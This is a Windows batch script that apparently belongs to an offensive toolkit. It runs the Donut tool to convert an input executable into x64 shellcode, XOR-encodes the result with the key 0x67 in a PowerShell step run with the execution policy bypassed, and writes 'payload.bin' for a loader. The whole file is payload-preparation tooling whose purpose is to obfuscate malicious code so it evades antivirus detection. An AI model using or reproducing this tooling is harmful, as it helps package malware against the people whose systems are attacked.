@echo off
SETLOCAL

:: Check for input argument
if "%~1"=="" (
    echo [!] Usage: format.bat "input.exe"
    pause
    exit /b 1
)

:: Define filenames
SET "INPUT_EXE=%~1"
SET "INPUT_FILE=payload_notxor.bin"
SET "OUTPUT_FILE=payload.bin"

:: Check if input EXE exists
if not exist "%~dp0%INPUT_EXE%" (
    echo [!] Error: Input file "%INPUT_EXE%" not found.
    pause
    exit /b 1
)

echo [*] Generating payload from %INPUT_EXE%...

:: Run Donut
donut.exe -i "%~dp0%INPUT_EXE%" -a 2 -t -o "%~dp0%INPUT_FILE%"

if errorlevel 1 (
    echo [!] Donut failed.
    pause
    exit /b 1
)

:: Check generated payload
if not exist "%~dp0%INPUT_FILE%" (
    echo [!] Error: Donut did not generate %INPUT_FILE%.
    pause
    exit /b 1
)

echo [*] XOR'ing payload (Key: 0x67)...

:: XOR payload using PowerShell
powershell -NoProfile -ExecutionPolicy Bypass -Command ^
    "$path = Join-Path '%~dp0' '%INPUT_FILE%';" ^
    "$outputPath = Join-Path '%~dp0' '%OUTPUT_FILE%';" ^
    "$bytes = [System.IO.File]::ReadAllBytes($path);" ^
    "$xorKey = 0x67;" ^
    "[byte[]]$xorBytes = foreach ($b in $bytes) { $b -bxor $xorKey };" ^
    "[System.IO.File]::WriteAllBytes($outputPath, $xorBytes);" ^
    "Write-Host '[+] Success!';" ^
    "Write-Host ('[*] Total Size: {0} bytes' -f $bytes.Count);"

if errorlevel 1 (
    echo [!] XOR operation failed.
    pause
    exit /b 1
)

:: Remove temporary file
del /f /q "%~dp0%INPUT_FILE%"

echo [+] Output created: %OUTPUT_FILE%
pause